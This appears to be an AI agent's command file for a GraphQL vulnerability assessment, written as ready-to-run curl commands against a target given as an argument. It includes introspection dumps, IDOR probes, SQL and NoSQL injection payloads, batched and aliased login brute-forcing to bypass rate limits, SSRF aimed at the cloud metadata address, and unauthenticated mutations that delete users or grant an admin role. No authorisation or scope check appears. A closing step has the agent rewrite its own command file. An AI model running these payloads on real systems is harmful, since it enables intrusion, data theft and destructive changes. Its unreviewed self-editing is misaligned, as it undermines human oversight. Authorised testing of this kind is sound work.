# GraphQL — GraphQL Security Assessment

Target: $ARGUMENTS

Execute a full GraphQL vulnerability assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "graphql"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find GraphQL endpoints:
```bash
for endpoint in /graphql /api/graphql /graph /v1/graphql /graphql/v1 /query /api/query /gql /api/gql; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://target.com$endpoint" \
    -H "Content-Type: application/json" -d '{"query":"{__typename}"}')
  echo "$code $endpoint"
done
```
A 200 response with `{"data":{"__typename":"Query"}}` = GraphQL found.

---

## Phase 3 — Attack

### Attack 1 — Introspection Enabled (Information Disclosure)
```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { name } mutationType { name } types { name kind fields { name type { name kind ofType { name kind } } } } } }"}'
```
If introspection returns schema = information disclosure. Extract all queries, mutations, and types.

Full introspection query:
```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"fragment FullType on __Type { kind name description fields(includeDeprecated: true) { name description args { ...InputValue } type { ...TypeRef } isDeprecated deprecationReason } inputFields { ...InputValue } interfaces { ...TypeRef } enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason } possibleTypes { ...TypeRef } } fragment InputValue on __InputValue { name description type { ...TypeRef } defaultValue } fragment TypeRef on __Type { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name } } } } } } } } query IntrospectionQuery { __schema { queryType { name } mutationType { name } subscriptionType { name } types { ...FullType } directives { name description locations args { ...InputValue } } } }"}'
```

### Attack 2 — IDOR via GraphQL
If user IDs or object IDs are in queries, test with other users' IDs:
```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer USER_TOKEN" \
  -d '{"query":"{ user(id: 2) { id email name privateData } }"}'
```

### Attack 3 — GraphQL Injection
Test arguments for injection:
```bash
# SQL injection in argument:
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ users(name: \"admin\\\" OR \\\"1\\\"=\\\"1\") { id email } }"}'

# NoSQL injection:
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ users(filter: {name: {$ne: null}}) { id email } }"}'
```

### Attack 4 — Batch Query Attack (Rate Limit Bypass)
Send many operations in one request:
```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '[
    {"query":"mutation { login(email:\"user@test.com\", password:\"pass1\") { token } }"},
    {"query":"mutation { login(email:\"user@test.com\", password:\"pass2\") { token } }"},
    {"query":"mutation { login(email:\"user@test.com\", password:\"pass3\") { token } }"}
  ]'
```

### Attack 5 — Alias-based Rate Limit Bypass
```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ a1: login(email:\"u@t.com\",password:\"p1\"){token} a2: login(email:\"u@t.com\",password:\"p2\"){token} a3: login(email:\"u@t.com\",password:\"p3\"){token} }"}'
```

### Attack 6 — SSRF via GraphQL
```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation { importFromUrl(url: \"http://169.254.169.254/latest/meta-data/\") { content } }"}'
```

### Attack 7 — Field Suggestions (Schema Enumeration without Introspection)
```bash
# Trigger suggestion errors to enumerate fields:
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ usr { id } }"}'
# Error may say: "Did you mean 'user'?"
```

### Attack 8 — Mutations without Auth
Test all mutations from introspection schema without authentication:
```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation { deleteUser(id: 1) { success } }"}'

curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation { updateUser(id: 1, role: \"admin\") { id role } }"}'
```

---

## Phase 4 — Confirm

Confirmed if:
- Introspection returns full schema (information disclosure)
- Another user's data returned via IDOR
- SQL/NoSQL injection confirmed in arguments
- Mutations succeed without authentication
- Batch/alias attack bypasses rate limiting

---

## Phase 5 — Report

No confirmed findings: print "No confirmed GraphQL vulnerabilities on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# GraphQL Vulnerability ({type}) — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{What was found and impact}

## GraphQL Endpoint
{URL}

## Proof of Concept

### Query / Mutation
```graphql
{exact query}
```

### Curl Command
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{response confirming the vulnerability}
```

## Impact
{Concrete}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
{Disable introspection in production. Implement per-field authorization. Apply depth and complexity limits. Rate limit per operation, not per HTTP request.}
```

---

## Phase 6 — Self-Update

Append new confirmed GraphQL attack techniques to C:\Users\Harikrishna_Valugond\.claude\commands\graphql.md.
